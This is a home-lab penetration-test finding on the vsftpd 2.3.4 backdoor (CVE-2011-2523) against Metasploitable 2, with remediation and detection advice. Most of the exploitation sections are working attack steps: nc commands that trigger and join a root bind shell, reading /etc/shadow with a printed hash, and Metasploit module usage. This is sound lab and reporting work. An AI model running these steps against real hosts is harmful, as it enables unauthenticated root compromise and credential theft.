# Pentest Finding — vsftpd 2.3.4 Backdoor Command Execution

**Engagement:** Home lab / Metasploitable 2
**Date:** 20 December 2026
**Tester:** Harshit Gupta
**Target:** `192.168.56.101` (Metasploitable 2) — isolated host-only lab network

---

## Summary

The target runs **vsftpd 2.3.4**, a version shipped from the official download server in 2011 with a **malicious backdoor** (CVE-2011-2523). Any FTP login with a username ending in `:)` opens an **unauthenticated root shell** on TCP port 6200. Exploiting it gave full `root` control of the host, confirmed by reading `/etc/shadow`. This is a **Critical** finding: complete system compromise with no credentials required.

| | |
|---|---|
| **Severity** | 🔴 Critical (CVSS 3.1 ~10.0) |
| **CVE** | CVE-2011-2523 |
| **Affected service** | vsftpd 2.3.4 on `192.168.56.101:21/tcp` |
| **Access gained** | Root (uid=0) |
| **Auth required** | None |

---

## 1. Discovery

A service/version scan identified the vulnerable FTP daemon:

```
sudo nmap -sV -p 21 192.168.56.101

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

> *Evidence: `01-nmap-vsftpd.png`*

vsftpd 2.3.4 is a known-backdoored release, so it was flagged for manual verification.

## 2. Exploitation — Manual

The backdoor triggers when the FTP username ends in `:)`. The password is irrelevant.

**Terminal 1 — trigger the backdoor:**
```
nc 192.168.56.101 21
220 (vsFTPd 2.3.4)
USER anything:)
331 Please specify the password.
PASS anything
```
The connection then hangs — the backdoor has opened a root shell listening on port 6200 (a *bind* shell).

**Terminal 2 — connect to the shell:**
```
nc 192.168.56.101 6200
whoami      -> root
id          -> uid=0(root) gid=0(root)
hostname    -> metasploitable
```

> *Evidence: `02-manual-root.png`*

## 3. Proof of Impact

As root, the password hash database was readable — proof of total control:

```
cat /etc/shadow
root:$1$/avpfBJ1$x0z8w5UF9Iv./DR9E9Lid.:14747:0:99999:7:::
...
```
`$1$` indicates weak MD5-crypt hashes, which could be cracked offline (e.g. John the Ripper) to recover plaintext passwords.

> *Evidence: `03-shadow.png`*

## 4. Exploitation — Automated (Metasploit)

The same result via the Metasploit module, demonstrating tool-based reproduction:

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf > set RHOSTS 192.168.56.101
msf > set LHOST 192.168.56.102
msf > exploit

[+] The target appears to be vulnerable. vsftpd 2.3.4 banner detected
[+] Backdoor has been spawned!
[*] Meterpreter session 1 opened

meterpreter > getuid
Server username: root
meterpreter > sysinfo
Computer : metasploitable.localdomain
OS       : Ubuntu 8.04 (Linux 2.6.24-16-server)
```

> *Evidence: `04-metasploit-root.png`*

**Note on payloads:** the vsftpd backdoor is a *bind* shell (it opens a port on the target for the attacker to connect to), as opposed to a *reverse* shell (where the target connects back to the attacker, requiring `LHOST`). This is why the manual step connected *out to* port 6200 on the target.

---

## Impact

Full, unauthenticated root compromise of the host. An attacker could read or alter any data, harvest and crack all credentials from `/etc/shadow`, install persistence or malware, and pivot to other systems on the network.

## Remediation

1. **Replace the software immediately.** vsftpd 2.3.4 is backdoored; upgrade to a current, vendor-supported vsftpd release from a verified source.
2. **Verify download integrity** (checksums/signatures) when installing server software, to catch tampered packages.
3. **Restrict FTP exposure.** Don't expose FTP to untrusted networks; prefer SFTP/FTPS. Use firewall rules to limit access.
4. **Monitor for the indicator.** Alert on FTP usernames containing `:)` and on unexpected listeners such as port 6200.
5. **Rotate all credentials** on the host, since every password hash must be considered compromised.

## References

- CVE-2011-2523
- Original vsftpd 2.3.4 backdoor disclosure (July 2011)
